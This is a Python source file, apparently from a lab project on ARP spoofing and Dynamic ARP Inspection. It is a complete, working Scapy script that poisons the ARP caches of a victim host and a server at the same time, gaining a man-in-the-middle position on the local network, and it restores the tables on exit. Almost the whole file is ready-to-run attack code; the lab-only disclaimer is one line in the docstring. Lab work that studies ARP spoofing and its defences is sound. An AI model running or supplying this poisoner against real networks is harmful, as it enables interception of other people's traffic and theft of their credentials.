#!/usr/bin/env python3
"""
arp_spoof.py
============
Custom bidirectional ARP cache poisoner built with Scapy.
Poisons victim <-> server simultaneously, enabling a transparent
Man-in-the-Middle position. Restores ARP tables cleanly on Ctrl+C.

Author : Ahmed El Euch
Project: arp-spoofing-dai-lab
Usage  : sudo python3 arp_spoof.py

IMPORTANT: For educational use in isolated lab environments only.
"""

from scapy.all import ARP, Ether, send, getmacbyip
import sys
import time
import signal

# ── Configuration — edit these before running ─────────────────────────────────
VICTIM_IP = "192.168.10.11"   # Ubuntu victim (adjust to your DHCP-assigned IP)
SERVER_IP = "192.168.10.20"   # HTTPServer-1 (static)
INTERVAL  = 2                 # seconds between poison bursts
# ──────────────────────────────────────────────────────────────────────────────


def get_mac(ip: str) -> str:
    """Resolve IP to MAC via ARP. Exits if host is unreachable."""
    mac = getmacbyip(ip)
    if mac is None:
        sys.exit(f"[!] Could not resolve MAC for {ip} — is the host up?")
    return mac


def spoof(target_ip: str, spoof_ip: str, attacker_mac: str) -> None:
    """
    Send a single gratuitous ARP reply to target_ip claiming:
    'spoof_ip is at attacker_mac'

    Key ARP fields:
      op=2     → ARP reply (no prior request needed — this is gratuitous ARP)
      psrc     → IP address we are impersonating
      hwsrc    → our own MAC address (attacker)
      pdst     → target we are poisoning
      hwdst    → target's real MAC

    RFC 826: a host receiving an ARP reply MUST update its cache with the
    sender's IP/MAC pair, even if unsolicited. This is the exploited behaviour.
    """
    pkt = ARP(
        op=2,
        pdst=target_ip,
        hwdst=get_mac(target_ip),
        psrc=spoof_ip,
        hwsrc=attacker_mac,
    )
    send(pkt, verbose=False)


def restore(victim_ip: str, victim_mac: str,
            server_ip: str, server_mac: str) -> None:
    """
    Send correct ARP replies to both hosts to restore original cache entries.
    Called automatically on Ctrl+C via SIGINT handler.
    """
    print("\n[*] Ctrl+C detected — restoring ARP tables...")
    send(ARP(op=2, pdst=victim_ip,  hwdst=victim_mac,
             psrc=server_ip,  hwsrc=server_mac), count=5, verbose=False)
    send(ARP(op=2, pdst=server_ip,  hwdst=server_mac,
             psrc=victim_ip,  hwsrc=victim_mac), count=5, verbose=False)
    print("[*] ARP tables restored. Exiting cleanly.")
    sys.exit(0)


def main() -> None:
    # Resolve real MACs before we start poisoning
    attacker_mac = Ether().src
    victim_mac   = get_mac(VICTIM_IP)
    server_mac   = get_mac(SERVER_IP)

    print("=" * 56)
    print("  ARP Cache Poisoner — Ahmed El Euch")
    print("=" * 56)
    print(f"  Victim  : {VICTIM_IP:<16}  ({victim_mac})")
    print(f"  Server  : {SERVER_IP:<16}  ({server_mac})")
    print(f"  Attacker: {'(this machine)':<16}  ({attacker_mac})")
    print("=" * 56)
    print(f"  Sending poison every {INTERVAL}s — Ctrl+C to stop & restore\n")

    # Register SIGINT handler — always restore ARP tables on exit
    signal.signal(
        signal.SIGINT,
        lambda s, f: restore(VICTIM_IP, victim_mac, SERVER_IP, server_mac),
    )

    count = 0
    while True:
        spoof(VICTIM_IP, SERVER_IP, attacker_mac)  # victim → believes Kali IS the server
        spoof(SERVER_IP, VICTIM_IP, attacker_mac)  # server → believes Kali IS the victim
        count += 2
        print(f"\r  [*] Packets sent: {count}", end="", flush=True)
        time.sleep(INTERVAL)


if __name__ == "__main__":
    main()
